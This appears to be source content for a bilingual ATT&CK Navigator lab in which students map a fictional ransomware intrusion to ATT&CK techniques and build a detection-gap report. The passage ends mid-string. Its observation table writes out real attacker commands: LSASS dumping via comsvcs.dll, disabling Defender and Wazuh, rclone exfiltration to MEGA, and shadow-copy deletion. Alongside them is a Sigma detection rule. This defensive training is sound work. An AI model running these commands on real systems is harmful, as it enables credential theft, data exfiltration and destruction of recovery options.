import type { Block, L10n } from '../types';

// Online version of P1-1-LAB_ATTACK_Navigator_Threat_Informed_Defense_20261125.01.
// Wording kept from the handout. The answer key (P1-1-KEY) is not part of the app.
const b = (en: string, fr: string): L10n => ({ en, fr });

const obs: [string, string, string, string, string][] = [
  ['1', 'D1 02:14', 'vpn-gw01', 'Attacker sends a crafted HTTP request to the internet-facing SSL-VPN portal and gets a shell on the appliance (unpatched vulnerability).', 'L’attaquant envoie une requête HTTP forgée au portail SSL-VPN exposé sur internet et obtient un shell sur l’équipement (vulnérabilité non corrigée).'],
  ['2', 'D1 02:31', 'owa-web01', 'A file `errorPage.aspx` is written in the IIS web root of the Outlook Web Access server; it accepts commands in a POST parameter.', 'Un fichier `errorPage.aspx` est écrit à la racine web IIS du serveur Outlook Web Access ; il accepte des commandes dans un paramètre POST.'],
  ['3', 'D1 02:40', 'owa-web01', '`w3wp.exe` launches `powershell.exe -nop -w hidden -enc JABjAD0A...` (Base64-encoded command).', '`w3wp.exe` lance `powershell.exe -nop -w hidden -enc JABjAD0A...` (commande encodée en Base64).'],
  ['4', 'D1 02:44', 'owa-web01', 'Beacon to `hxxps://cdn-sync[.]live` every 60 s using normal HTTPS POST requests.', 'Beacon vers `hxxps://cdn-sync[.]live` toutes les 60 s avec des requêtes HTTPS POST ordinaires.'],
  ['5', 'D1 02:52', 'owa-web01', '`schtasks /create /tn "GoogleUpdateTaskMachineCore" /tr C:\\ProgramData\\gup.exe /sc onlogon /ru SYSTEM`', '`schtasks /create /tn "GoogleUpdateTaskMachineCore" /tr C:\\ProgramData\\gup.exe /sc onlogon /ru SYSTEM`'],
  ['6', 'D1 03:05', 'owa-web01', '`rundll32.exe C:\\Windows\\System32\\comsvcs.dll MiniDump 624 C:\\Temp\\o.dmp full` (PID 624 = lsass.exe).', '`rundll32.exe C:\\Windows\\System32\\comsvcs.dll MiniDump 624 C:\\Temp\\o.dmp full` (PID 624 = lsass.exe).'],
  ['7', 'D1 03:20', 'owa-web01', '`net group "Domain Admins" /domain` and `net user svc_backup /domain`', '`net group "Domain Admins" /domain` et `net user svc_backup /domain`'],
  ['8', 'D1 03:26', 'owa-web01', '`AdFind.exe -f objectcategory=computer > pcs.txt`, followed by a ping sweep of 10.1.0.0/16.', '`AdFind.exe -f objectcategory=computer > pcs.txt`, suivi d’un balayage ping de 10.1.0.0/16.'],
  ['9', 'D1 03:41', 'dc01', 'Interactive logon to the domain controller with the `svc_backup` account (a Domain Admin) from owa-web01.', 'Ouverture de session interactive sur le contrôleur de domaine avec le compte `svc_backup` (un Domain Admin) depuis owa-web01.'],
  ['10', 'D1 03:55', 'fs01', '`mstsc.exe` session from owa-web01 to the file server fs01 using `svc_backup`.', 'Session `mstsc.exe` depuis owa-web01 vers le serveur de fichiers fs01 avec `svc_backup`.'],
  ['11', 'D2 01:10', '35 servers', 'PsExec copies `gup.exe` to `\\\\<host>\\ADMIN$` and starts it as a service on 35 servers.', 'PsExec copie `gup.exe` vers `\\\\<host>\\ADMIN$` et le démarre comme service sur 35 serveurs.'],
  ['12', 'D2 01:22', '35 servers', '`Set-MpPreference -DisableRealtimeMonitoring $true`; `net stop wazuh-agent`', '`Set-MpPreference -DisableRealtimeMonitoring $true` ; `net stop wazuh-agent`'],
  ['13', 'D2 01:40', 'fs01', '`7z.exe a -pS3cr3t hr_fin.7z D:\\HR D:\\Finance` (42 GB)', '`7z.exe a -pS3cr3t hr_fin.7z D:\\HR D:\\Finance` (42 Go)'],
  ['14', 'D2 02:05', 'fs01', '`rclone.exe copy hr_fin.7z mega:backup --transfers 8` (upload to MEGA cloud storage).', '`rclone.exe copy hr_fin.7z mega:backup --transfers 8` (envoi vers le stockage cloud MEGA).'],
  ['15', 'D2 04:30', '35 servers', '`vssadmin delete shadows /all /quiet` and `bcdedit /set {default} recoveryenabled No`', '`vssadmin delete shadows /all /quiet` et `bcdedit /set {default} recoveryenabled No`'],
  ['16', 'D2 04:32', '35 servers', 'Files renamed `*.oasis` and ransom note `README_OASIS.txt` dropped; ESXi VMs encrypted.', 'Fichiers renommés en `*.oasis` et note de rançon `README_OASIS.txt` déposée ; VM ESXi chiffrées.'],
];

export const p11Content: Block[] = [
  { type: 'h2', id: 'overview', text: b('Lab overview', 'Présentation du lab') },
  { type: 'p', text: b(
    'In Part 1 you met MITRE ATT&CK as a common language for adversary behaviour. In this lab you will use it the way a SOC does: you read a threat-intelligence report about a real-world-style ransomware intrusion, map every observed behaviour to ATT&CK, overlay what your SOC can actually detect, and turn the result into a short, prioritised improvement plan for management.',
    'En partie 1, vous avez découvert MITRE ATT&CK comme langage commun pour décrire le comportement adverse. Dans ce lab, vous l’utilisez comme un SOC : vous lisez un rapport de threat intelligence sur une intrusion ransomware de type réel, vous rattachez chaque comportement observé à ATT&CK, vous superposez ce que votre SOC sait réellement détecter, et vous en tirez un plan d’amélioration court et priorisé pour la direction.') },
  { type: 'callout', tone: 'tip', title: b('Core security concept', 'Concept de sécurité clé'), text: b(
    'Threat-informed defense means choosing what to log, detect and harden based on what adversaries really do, not on what a product brochure covers. ATT&CK is the shared map; ATT&CK Navigator is the tool that lets you colour that map, compare layers and see your blind spots at a glance.',
    'La défense guidée par la menace consiste à choisir quoi journaliser, détecter et durcir selon ce que font réellement les adversaires, pas selon la brochure d’un produit. ATT&CK est la carte commune ; ATT&CK Navigator est l’outil qui permet de colorer cette carte, de comparer des couches et de voir vos angles morts d’un coup d’œil.') },
  { type: 'img', src: 'img/p1-1-loop.jpg', alt: b('Five steps in a loop: 1 Read CTI, 2 Map, 3 Compare, 4 Prioritise, 5 Improve, then repeat with every new CTI report, incident or red-team exercise.', 'Cinq étapes en boucle : 1 Lire la CTI, 2 Cartographier, 3 Comparer, 4 Prioriser, 5 Améliorer, puis recommencer à chaque nouveau rapport CTI, incident ou exercice red team.'), caption: b('Figure 1 · The threat-informed defense loop practised in this lab', 'Figure 1 · La boucle de défense guidée par la menace pratiquée dans ce lab') },
  { type: 'h3', text: b('Learning objectives', 'Objectifs pédagogiques') },
  { type: 'list', items: [
    b('Navigate the ATT&CK Enterprise matrix (tactics, techniques, sub-techniques) in ATT&CK Navigator', 'Naviguer dans la matrice ATT&CK Enterprise (tactiques, techniques, sous-techniques) avec ATT&CK Navigator'),
    b('Translate narrative CTI observations into ATT&CK tactics and technique IDs, and justify each mapping', 'Traduire des observations CTI rédigées en tactiques et ID de techniques ATT&CK, et justifier chaque correspondance'),
    b('Import, read and interpret a detection-coverage layer scored 0 to 3', 'Importer, lire et interpréter une couche de couverture de détection notée de 0 à 3'),
    b('Combine two layers with a score expression to reveal detection gaps along the attack chain', 'Combiner deux couches avec une expression de score pour révéler les lacunes de détection le long de la chaîne d’attaque'),
    b('Prioritise gaps by impact and effort, and present them as an actionable one-page gap report', 'Prioriser les lacunes selon l’impact et l’effort, et les présenter dans un rapport d’une page exploitable'),
  ] },

  { type: 'h2', id: 'scenario', text: b('Scenario', 'Scénario') },
  { type: 'p', text: b(
    'You are a SOC analyst at Atlas Agro Logistics (AAL), a fictional Moroccan logistics company (1,800 staff, ports of Casablanca and Tanger Med). The national CERT has shared report CTI-2026-117 about the ransomware group GRAY OASIS, which recently hit a regional peer through its SSL-VPN. AAL uses the same VPN appliance. The CISO asks one question: “If GRAY OASIS ran the same playbook against us tomorrow, where would we see it, and where would we be blind?” You have until the end of the session to answer with evidence.',
    'Vous êtes analyste SOC chez Atlas Agro Logistics (AAL), une entreprise logistique marocaine fictive (1 800 employés, ports de Casablanca et Tanger Med). Le CERT national a partagé le rapport CTI-2026-117 sur le groupe ransomware GRAY OASIS, qui a récemment frappé une entreprise de la région via son SSL-VPN. AAL utilise le même équipement VPN. Le RSSI pose une seule question : « Si GRAY OASIS appliquait le même mode opératoire contre nous demain, où le verrions-nous, et où serions-nous aveugles ? » Vous avez jusqu’à la fin de la séance pour répondre, preuves à l’appui.') },
  { type: 'callout', tone: 'instructor', title: b('Fictional scenario', 'Scénario fictif'), text: b(
    'GRAY OASIS, AAL and CTI-2026-117 are invented for training. The behaviours, however, are drawn from public ransomware reporting and map to real ATT&CK techniques.',
    'GRAY OASIS, AAL et CTI-2026-117 sont inventés pour la formation. Les comportements, en revanche, viennent de rapports publics sur des ransomwares et correspondent à de vraies techniques ATT&CK.') },
  { type: 'h3', text: b('Lab environment', 'Environnement du lab') },
  { type: 'table', head: [b('Item', 'Élément'), b('Details', 'Détails')], rows: [
    ['ATT&CK Navigator', b('https://mitre-attack.github.io/attack-navigator/ (runs in the browser; nothing is uploaded to a server)', 'https://mitre-attack.github.io/attack-navigator/ (fonctionne dans le navigateur ; rien n’est envoyé à un serveur)')],
    [b('ATT&CK content', 'Contenu ATT&CK'), b('Enterprise ATT&CK v20 (15 tactics, 227 techniques, 479 sub-techniques)', 'Enterprise ATT&CK v20 (15 tactiques, 227 techniques, 479 sous-techniques)')],
    [b('File provided', 'Fichier fourni'), b('AAL_SOC_coverage_layer.json: the SOC’s self-assessed detection coverage (Task C)', 'AAL_SOC_coverage_layer.json : la couverture de détection auto-évaluée du SOC (tâche C)')],
    [b('Report', 'Rapport'), b('CTI-2026-117 excerpt, below', 'Extrait de CTI-2026-117, ci-dessous')],
    [b('Deliverables', 'Livrables'), b('Attack layer (.json), gap layer (.svg or .png), one-page gap report (Task E)', 'Couche d’attaque (.json), couche des lacunes (.svg ou .png), rapport des lacunes d’une page (tâche E)')],
  ] },
  { type: 'callout', tone: 'warning', title: b('What changed in ATT&CK v20', 'Ce qui a changé dans ATT&CK v20'), text: b(
    'The old Defense Evasion tactic is now split into Stealth (hiding activity) and Defense Impairment (breaking security controls). For example, Disable or Modify Tools is now T1685 under Defense Impairment; its former ID T1562.001 is revoked. Slides or reports written before 2026 may still show the old IDs.',
    'L’ancienne tactique Defense Evasion est désormais séparée en Stealth (cacher l’activité) et Defense Impairment (casser les contrôles de sécurité). Par exemple, Disable or Modify Tools est maintenant T1685 sous Defense Impairment ; son ancien ID T1562.001 est révoqué. Les supports ou rapports antérieurs à 2026 peuvent encore montrer les anciens ID.') },
  { type: 'callout', tone: 'tip', title: b('No Internet in the lab room?', 'Pas d’internet dans la salle ?'), text: b('Ask your instructor for the local copy of Navigator. All tasks work identically offline.', 'Demandez à votre formateur la copie locale de Navigator. Toutes les tâches fonctionnent de la même façon hors ligne.') },

  { type: 'h2', id: 'cti', text: b('CTI report CTI-2026-117 (excerpt)', 'Rapport CTI-2026-117 (extrait)') },
  { type: 'p', text: b(
    'TLP:CLEAR · Summary. GRAY OASIS is a financially motivated double-extortion group active since 2025. In the reported intrusion, the group needed 27 hours from initial access to encryption. Operators worked mostly at night, used legitimate administration tools (PsExec, RDP, 7-Zip, rclone) and disabled security tools before deploying the encryptor. Stolen data was published on a leak site nine days later.',
    'TLP:CLEAR · Résumé. GRAY OASIS est un groupe de double extorsion à motivation financière, actif depuis 2025. Dans l’intrusion rapportée, le groupe a mis 27 heures entre l’accès initial et le chiffrement. Les opérateurs ont surtout agi la nuit, utilisé des outils d’administration légitimes (PsExec, RDP, 7-Zip, rclone) et désactivé les outils de sécurité avant de déployer le chiffreur. Les données volées ont été publiées sur un site de fuite neuf jours plus tard.') },
  { type: 'img', src: 'img/p1-1-timeline.jpg', alt: b('Timeline of the 16 observations over two nights, from the VPN exploit at D1 02:14 to encryption at D2 04:32.', 'Chronologie des 16 observations sur deux nuits, de l’exploitation du VPN à J1 02:14 au chiffrement à J2 04:32.'), caption: b('Figure 2 · Intrusion timeline; the numbers match the observation table below', 'Figure 2 · Chronologie de l’intrusion ; les numéros correspondent au tableau des observations ci-dessous') },
  { type: 'h3', text: b('Observed behaviours', 'Comportements observés') },
  { type: 'table', head: [b('#', '#'), b('Time', 'Heure'), b('Host', 'Hôte'), b('Observation (from forensic evidence)', 'Observation (issue des preuves forensiques)')],
    rows: obs.map(([n, time, host, en, fr]) => [n, time, host === '35 servers' ? b('35 servers', '35 serveurs') : host, b(en, fr)]) },

  { type: 'h2', id: 'task-a', text: b('Task A · Get to know ATT&CK Navigator (10 min)', 'Tâche A · Prendre en main ATT&CK Navigator (10 min)') },
  { type: 'p', text: b('Open Navigator, create an empty Enterprise layer and learn the four controls you will use all lab long: search, multi-select, score and comment.', 'Ouvrez Navigator, créez une couche Enterprise vide et apprenez les quatre contrôles que vous utiliserez tout au long du lab : recherche, sélection multiple, score et commentaire.') },
  { type: 'step', n: 'A1', title: b('Create a new layer', 'Créer une nouvelle couche'), blocks: [
    { type: 'list', ordered: true, items: [
      b('Open https://mitre-attack.github.io/attack-navigator/ in Chrome, Edge or Firefox.', 'Ouvrez https://mitre-attack.github.io/attack-navigator/ dans Chrome, Edge ou Firefox.'),
      b('Click Create New Layer → Enterprise. Check that the version selector shows v20.', 'Cliquez sur Create New Layer → Enterprise. Vérifiez que le sélecteur de version affiche v20.'),
      b('Rename the tab: layer controls → layer information → name it `TEAMx - GRAY OASIS attack`.', 'Renommez l’onglet : layer controls → layer information → nommez-le `TEAMx - GRAY OASIS attack`.'),
    ] },
  ] },
  { type: 'step', n: 'A2', title: b('Find a technique and its sub-techniques', 'Trouver une technique et ses sous-techniques'), blocks: [
    { type: 'list', ordered: true, items: [
      b('Click the small grip on the right of OS Credential Dumping (T1003), in the Credential Access column, to expand its sub-techniques.', 'Cliquez sur la petite poignée à droite de OS Credential Dumping (T1003), dans la colonne Credential Access, pour déplier ses sous-techniques.'),
      b('Use the magnifier (search & multiselect) and type LSASS. On the T1003.001 LSASS Memory line, click the **select** button (clicking the name alone does nothing). The cell gets a blue outline in the matrix: selected is not colored, colors come later with scores.', 'Utilisez la loupe (search & multiselect) et tapez LSASS. Sur la ligne T1003.001 LSASS Memory, cliquez sur le bouton **select** (cliquer sur le nom seul ne fait rien). La case reçoit un contour bleu dans la matrice : sélectionné n’est pas coloré, les couleurs viennent plus tard avec les scores.'),
      b('Close the search panel; right-click LSASS Memory → view technique. Its ATT&CK page opens in a new browser tab (allow pop-ups if nothing opens).', 'Fermez le panneau de recherche ; clic droit sur LSASS Memory → view technique. Sa page ATT&CK s’ouvre dans un nouvel onglet (autorisez les pop-ups si rien ne s’ouvre).'),
    ] },
    { type: 'question', q: { id: 'p11-a1', kind: 'short', prompt: b('A-1 · How many tactics (columns) does the Enterprise matrix show?', 'A-1 · Combien de tactiques (colonnes) la matrice Enterprise affiche-t-elle ?') } },
    { type: 'question', q: { id: 'p11-a2', kind: 'long', prompt: b('A-2 · How many sub-techniques does T1003 OS Credential Dumping have? Name two that target Active Directory.', 'A-2 · Combien de sous-techniques compte T1003 OS Credential Dumping ? Citez-en deux qui visent Active Directory.') } },
    { type: 'question', q: { id: 'p11-a3', kind: 'long', prompt: b('A-3 · Which tactic has the most techniques? Why do you think attackers need so many variants there?', 'A-3 · Quelle tactique compte le plus de techniques ? Pourquoi, à votre avis, les attaquants ont-ils besoin d’autant de variantes à cet endroit ?') } },
  ] },

  { type: 'h2', id: 'task-b', text: b('Task B · Map the CTI report to ATT&CK (30 min)', 'Tâche B · Rattacher le rapport CTI à ATT&CK (30 min)') },
  { type: 'p', text: b('For each of the 16 observations, decide what the adversary was trying to achieve (tactic) and how (technique or sub-technique). Then record the result as your attack layer in Navigator.', 'Pour chacune des 16 observations, déterminez ce que l’adversaire cherchait à obtenir (tactique) et comment (technique ou sous-technique). Enregistrez ensuite le résultat comme couche d’attaque dans Navigator.') },
  { type: 'step', n: 'B1', title: b('Fill the mapping worksheet', 'Remplir la grille de correspondance'), blocks: [
    { type: 'p', text: b('Work from the observation text, not from tool names. Ask yourself: what is the goal of this action? Use the most specific sub-technique that the evidence supports.', 'Partez du texte de l’observation, pas du nom des outils. Demandez-vous : quel est le but de cette action ? Utilisez la sous-technique la plus précise que les preuves permettent.') },
    { type: 'callout', tone: 'checkpoint', title: b('Worked example: observation 1', 'Exemple corrigé : observation 1'), text: b('Initial Access · T1190 · Exploit Public-Facing Application · confidence H.', 'Initial Access · T1190 · Exploit Public-Facing Application · confiance H.') },
    { type: 'question', q: { id: 'p11-b1', kind: 'table', prompt: b('Mapping worksheet (observations 2 to 16)', 'Grille de correspondance (observations 2 à 16)'),
      columns: [b('Tactic', 'Tactique'), b('Technique ID', 'ID de technique'), b('Technique / sub-technique name', 'Nom de la technique / sous-technique'), b('Confidence (H/M/L)', 'Confiance (H/M/L)')],
      rows: 15, rowLabels: Array.from({ length: 15 }, (_, i) => String(i + 2)) } },
    { type: 'callout', tone: 'tip', title: b('Mapping tips', 'Conseils de correspondance'), text: b(
      'One observation can map to more than one technique (for example, a command line that both discovers and executes): note the main one and add the second in the comment. Some techniques belong to several tactics: Valid Accounts can be Initial Access, Persistence, Privilege Escalation or Stealth, so choose the tactic that matches why the account was used at that moment. Tools are not techniques: PsExec, rclone or 7-Zip can each support several techniques, so map the behaviour.',
      'Une observation peut correspondre à plusieurs techniques (par exemple, une ligne de commande qui découvre et exécute) : notez la principale et ajoutez la seconde en commentaire. Certaines techniques appartiennent à plusieurs tactiques : Valid Accounts peut relever de Initial Access, Persistence, Privilege Escalation ou Stealth, choisissez donc la tactique qui correspond à la raison de l’usage du compte à ce moment-là. Les outils ne sont pas des techniques : PsExec, rclone ou 7-Zip peuvent chacun servir plusieurs techniques, rattachez donc le comportement.') },
  ] },
  { type: 'step', n: 'B2', title: b('Annotate the attack layer', 'Annoter la couche d’attaque'), blocks: [
    { type: 'list', ordered: true, items: [
      b('Search each technique ID, select it, and set score = 1 (the “123” icon in the technique controls).', 'Recherchez chaque ID de technique, sélectionnez-le et mettez score = 1 (l’icône « 123 » dans les contrôles de technique).'),
      b('Add a comment with the observation number, e.g. `Obs 6 - comsvcs.dll MiniDump of lsass`.', 'Ajoutez un commentaire avec le numéro d’observation, par exemple `Obs 6 - comsvcs.dll MiniDump of lsass`.'),
      b('When all 16 are scored, open layer controls → color setup and set the gradient from white (0) to red (1).', 'Quand les 16 sont notées, ouvrez layer controls → color setup et réglez le dégradé du blanc (0) au rouge (1).'),
      b('Turn on expand annotated sub-techniques so that sub-techniques are visible in the matrix.', 'Activez expand annotated sub-techniques pour que les sous-techniques soient visibles dans la matrice.'),
    ] },
  ] },
  { type: 'step', n: 'B3', title: b('Save your work', 'Enregistrer votre travail'), blocks: [
    { type: 'p', text: b('Click download layer as JSON and save it as `TEAMx_attack_layer.json`. Navigator keeps nothing after you close the tab.', 'Cliquez sur download layer as JSON et enregistrez-la sous `TEAMx_attack_layer.json`. Navigator ne garde rien une fois l’onglet fermé.') },
    { type: 'question', q: { id: 'p11-b-1', kind: 'long', prompt: b('B-1 · Which observations were hardest to map, and which alternatives did your team discuss?', 'B-1 · Quelles observations ont été les plus difficiles à rattacher, et quelles alternatives votre équipe a-t-elle discutées ?') } },
    { type: 'question', q: { id: 'p11-b-2', kind: 'long', prompt: b('B-2 · Which tactics of the matrix did GRAY OASIS not use? Does that mean AAL can ignore them?', 'B-2 · Quelles tactiques de la matrice GRAY OASIS n’a-t-il pas utilisées ? Cela veut-il dire qu’AAL peut les ignorer ?') } },
  ] },

  { type: 'h2', id: 'task-c', text: b('Task C · Import the SOC coverage layer (10 min)', 'Tâche C · Importer la couche de couverture du SOC (10 min)') },
  { type: 'p', text: b('AAL’s detection engineers rated each technique they believe they can see. Load their layer and read it critically.', 'Les ingénieurs détection d’AAL ont noté chaque technique qu’ils pensent voir. Chargez leur couche et lisez-la avec un œil critique.') },
  { type: 'step', n: 'C1', title: b('Open the coverage layer', 'Ouvrir la couche de couverture'), blocks: [
    { type: 'list', ordered: true, items: [
      b('Download `AAL_SOC_coverage_layer.json` from the files of this activity (top of the page).', 'Téléchargez `AAL_SOC_coverage_layer.json` dans les fichiers de cette activité (en haut de la page).'),
      b('In Navigator, click the + tab → Open Existing Layer → Upload from local and choose the file.', 'Dans Navigator, cliquez sur l’onglet + → Open Existing Layer → Upload from local et choisissez le fichier.'),
      b('Hover over coloured techniques to read the comment explaining the score.', 'Survolez les techniques colorées pour lire le commentaire qui explique le score.'),
    ] },
    { type: 'table', head: [b('Score', 'Score'), b('Meaning', 'Signification'), b('Example in the AAL layer', 'Exemple dans la couche AAL')], rows: [
      ['0', b('No visibility: the data is not even collected', 'Aucune visibilité : les données ne sont même pas collectées'), b('SMB admin-share access (EID 5140/5145) not collected', 'Accès aux partages admin SMB (EID 5140/5145) non collecté')],
      ['1', b('Logs collected, but no rule or analytic', 'Logs collectés, mais aucune règle ni analyse'), b('Proxy logs exist, nobody looks for beacons', 'Les logs du proxy existent, personne n’y cherche de beacons')],
      ['2', b('A rule exists but has never been tested', 'Une règle existe mais n’a jamais été testée'), b('Wazuh rule on `vssadmin delete shadows`', 'Règle Wazuh sur `vssadmin delete shadows`')],
      ['3', b('Rule tested by a purple-team or atomic test', 'Règle testée par un exercice purple team ou un test atomique'), b('Ransomware behaviour + canary files on file servers', 'Comportement ransomware + fichiers canaris sur les serveurs de fichiers')],
    ] },
    { type: 'question', q: { id: 'p11-c1', kind: 'long', prompt: b('C-1 · The coverage layer scores T1486 Data Encrypted for Impact at 3. Why is a perfect score on the last step of the chain of little comfort?', 'C-1 · La couche de couverture note T1486 Data Encrypted for Impact à 3. Pourquoi un score parfait sur la dernière étape de la chaîne rassure-t-il peu ?') } },
    { type: 'question', q: { id: 'p11-c2', kind: 'long', prompt: b('C-2 · Name one weakness of a self-assessed coverage score, and one way to make it more objective.', 'C-2 · Citez une faiblesse d’un score de couverture auto-évalué, et un moyen de le rendre plus objectif.') } },
  ] },

  { type: 'h2', id: 'task-d', text: b('Task D · Combine layers to reveal the gaps (20 min)', 'Tâche D · Combiner les couches pour révéler les lacunes (20 min)') },
  { type: 'p', text: b('Let Navigator compute, for every technique GRAY OASIS used, how blind AAL is. A technique that was used (a = 1) and has no coverage (b = 0) gets the maximum gap score of 3.', 'Laissez Navigator calculer, pour chaque technique utilisée par GRAY OASIS, à quel point AAL est aveugle. Une technique utilisée (a = 1) et sans couverture (b = 0) obtient le score de lacune maximal de 3.') },
  { type: 'img', src: 'img/p1-1-gap.jpg', alt: b('The attack layer (a) and the coverage layer (b) are combined with the expression a × (3 − b) into a gap layer scored 0 to 3.', 'La couche d’attaque (a) et la couche de couverture (b) sont combinées par l’expression a × (3 − b) en une couche des lacunes notée de 0 à 3.'), caption: b('Figure 3 · Building the gap layer from two layers', 'Figure 3 · Construire la couche des lacunes à partir de deux couches') },
  { type: 'step', n: 'D1', title: b('Create the gap layer', 'Créer la couche des lacunes'), blocks: [
    { type: 'list', ordered: true, items: [
      b('Make sure both layers are open in tabs. Navigator labels them a and b in tab order: check the letters in the next dialog.', 'Vérifiez que les deux couches sont ouvertes dans des onglets. Navigator les nomme a et b dans l’ordre des onglets : vérifiez les lettres dans la fenêtre suivante.'),
      b('Click + → Create Layer from Other Layers, domain Enterprise ATT&CK v20.', 'Cliquez sur + → Create Layer from Other Layers, domaine Enterprise ATT&CK v20.'),
      b('In score expression type the expression below (swap a and b if your attack layer is b).', 'Dans score expression, tapez l’expression ci-dessous (inversez a et b si votre couche d’attaque est b).'),
      b('Under gradient, choose the layer’s own gradient later; under comments and legend, inherit from the coverage layer. Click Create Layer.', 'Pour gradient, choisissez le dégradé de la couche plus tard ; pour comments et legend, héritez de la couche de couverture. Cliquez sur Create Layer.'),
    ] },
    { type: 'code', lang: 'text', title: 'Score expression', code: `# Score expression - gap score per technique
a * (3 - b)
# a = attack layer (1 = used by GRAY OASIS, empty = 0)
# b = coverage layer (0 none ... 3 tested detection)` },
  ] },
  { type: 'step', n: 'D2', title: b('Make the gap readable', 'Rendre les lacunes lisibles'), blocks: [
    { type: 'list', ordered: true, items: [
      b('Open color setup: minimum 0 = white, maximum 3 = dark red. Add legend items 0, 1, 2, 3.', 'Ouvrez color setup : minimum 0 = blanc, maximum 3 = rouge foncé. Ajoutez les éléments de légende 0, 1, 2, 3.'),
      b('Rename the layer `TEAMx - GAP GRAY OASIS vs AAL` and sort by score (sorting button) to bring the reddest cells to the top.', 'Renommez la couche `TEAMx - GAP GRAY OASIS vs AAL` et triez par score (bouton de tri) pour faire remonter les cellules les plus rouges.'),
      b('Export with render layer to SVG (or a screenshot) for your report.', 'Exportez avec render layer to SVG (ou une capture d’écran) pour votre rapport.'),
    ] },
    { type: 'question', q: { id: 'p11-d1', kind: 'long', prompt: b('D-1 · List every technique with gap score 3. In which phase of the intrusion (Figure 2) do they cluster?', 'D-1 · Listez toutes les techniques avec un score de lacune de 3. Dans quelle phase de l’intrusion (figure 2) se regroupent-elles ?') } },
    { type: 'question', q: { id: 'p11-d2', kind: 'long', prompt: b('D-2 · Using coverage ≥ 2 as “AAL would probably alert”, what is the first observation that would have produced an alert, and how many hours before encryption was that?', 'D-2 · En prenant une couverture ≥ 2 comme « AAL alerterait probablement », quelle est la première observation qui aurait produit une alerte, et combien d’heures avant le chiffrement ?') } },
    { type: 'question', q: { id: 'p11-d3', kind: 'long', prompt: b('D-3 · Which single gap, if closed, would have given AAL the earliest warning?', 'D-3 · Quelle lacune unique, une fois comblée, aurait donné à AAL l’alerte la plus précoce ?') } },
  ] },

  { type: 'h2', id: 'task-e', text: b('Task E · Prioritise and write the gap report (25 min)', 'Tâche E · Prioriser et rédiger le rapport des lacunes (25 min)') },
  { type: 'p', text: b('A red cell is not yet a plan. Pick the five gaps you would close first and explain why, with the telemetry and detection logic needed. Consider how early the technique appears in the chain, how damaging it is, how often ransomware groups use it, and how cheap it is to fix.', 'Une cellule rouge n’est pas encore un plan. Choisissez les cinq lacunes à combler en premier et expliquez pourquoi, avec la télémétrie et la logique de détection nécessaires. Tenez compte du moment où la technique apparaît dans la chaîne, de sa gravité, de sa fréquence chez les groupes ransomware et du coût de la correction.') },
  { type: 'question', q: { id: 'p11-e1', kind: 'table', prompt: b('Top 5 gaps', 'Top 5 des lacunes'),
    columns: [b('Technique (ID)', 'Technique (ID)'), b('Why it matters', 'Pourquoi c’est important'), b('Telemetry needed', 'Télémétrie nécessaire'), b('Detection / hardening idea', 'Idée de détection / durcissement'), b('Effort (L/M/H)', 'Effort (L/M/H)')],
    rows: 5, rowLabels: ['1', '2', '3', '4', '5'] } },
  { type: 'h3', text: b('Example detection idea (for inspiration)', 'Exemple d’idée de détection (pour s’inspirer)') },
  { type: 'p', text: b('This simplified Sigma-style rule detects a process opening LSASS memory with read rights, the core of observation 6. It needs Sysmon Event ID 10 on servers, which AAL does not collect yet.', 'Cette règle simplifiée de style Sigma détecte un processus qui ouvre la mémoire de LSASS avec des droits de lecture, le cœur de l’observation 6. Elle nécessite l’Event ID 10 de Sysmon sur les serveurs, qu’AAL ne collecte pas encore.') },
  { type: 'code', lang: 'yaml', title: 'Sigma (simplified)', code: `title: LSASS memory access by unusual process
logsource: { product: windows, service: sysmon }
detection:
  sel:
    EventID: 10
    TargetImage|endswith: '\\lsass.exe'
    GrantedAccess|contains: ['0x1010', '0x1410', '0x1fffff']
  filter_legit:
    SourceImage|endswith: ['\\MsMpEng.exe', '\\wazuh-agent.exe']
  condition: sel and not filter_legit
level: high
tags: [attack.credential-access, attack.t1003.001]` },
  { type: 'h3', text: b('The one-page gap report', 'Le rapport des lacunes d’une page') },
  { type: 'p', text: b('Write it for the CISO, not for analysts. Use this structure:', 'Rédigez-le pour le RSSI, pas pour les analystes. Utilisez cette structure :') },
  { type: 'list', items: [
    b('Bottom line (2 sentences): would AAL detect GRAY OASIS, and when?', 'Conclusion (2 phrases) : AAL détecterait-elle GRAY OASIS, et quand ?'),
    b('Gap map: your gap layer image.', 'Carte des lacunes : l’image de votre couche des lacunes.'),
    b('Top 5 actions: the table above, in plain language.', 'Top 5 des actions : le tableau ci-dessus, en langage simple.'),
    b('Quick wins this month vs projects this quarter.', 'Gains rapides ce mois-ci vs projets ce trimestre.'),
    b('What we will re-test (purple-team) to move scores from 2 to 3.', 'Ce que nous allons retester (purple team) pour passer les scores de 2 à 3.'),
  ] },
  { type: 'question', q: { id: 'p11-e2', kind: 'long', prompt: b('Your one-page gap report', 'Votre rapport des lacunes d’une page'), hint: b('Paste the text here. Add the gap layer image in the evidence link below.', 'Collez le texte ici. Ajoutez l’image de la couche des lacunes dans le lien de preuve ci-dessous.') } },
  { type: 'question', q: { id: 'p11-ev', kind: 'evidence', prompt: b('Deliverables: your attack layer (.json) and your gap layer image (.svg or .png).', 'Livrables : votre couche d’attaque (.json) et l’image de votre couche des lacunes (.svg ou .png).') } },

  { type: 'h2', id: 'assessment', text: b('Deliverables and assessment', 'Livrables et évaluation') },
  { type: 'table', head: [b('Deliverable', 'Livrable'), b('Criteria', 'Critères'), b('Points', 'Points')], rows: [
    [b('Attack layer (.json)', 'Couche d’attaque (.json)'), b('16 observations mapped; correct tactic and most specific sub-technique; comments reference observation numbers', '16 observations rattachées ; bonne tactique et sous-technique la plus précise ; commentaires avec les numéros d’observation'), '35'],
    [b('Gap layer (image)', 'Couche des lacunes (image)'), b('Correct expression, readable gradient and legend, sorted', 'Expression correcte, dégradé et légende lisibles, triée'), '15'],
    [b('Worksheet answers A–D', 'Réponses A–D'), b('Short, evidence-based answers', 'Réponses courtes, fondées sur des preuves'), '20'],
    [b('Gap report (1 page)', 'Rapport des lacunes (1 page)'), b('Clear bottom line; top-5 justified by chain position, impact and effort; feasible telemetry', 'Conclusion claire ; top 5 justifié par la position dans la chaîne, l’impact et l’effort ; télémétrie réaliste'), '30'],
  ] },
  { type: 'callout', tone: 'tip', title: b('Going further (optional)', 'Pour aller plus loin (optionnel)'), text: b(
    'Open the ATT&CK page of a real group that uses similar tradecraft and compare its techniques with GRAY OASIS using a third layer (expression a + c). Add a layer for the Part 3 IoT/OT scenario using the ATT&CK for ICS domain. Re-score the coverage layer after the Mini SOC lab, once Wazuh and Sysmon rules are in place.',
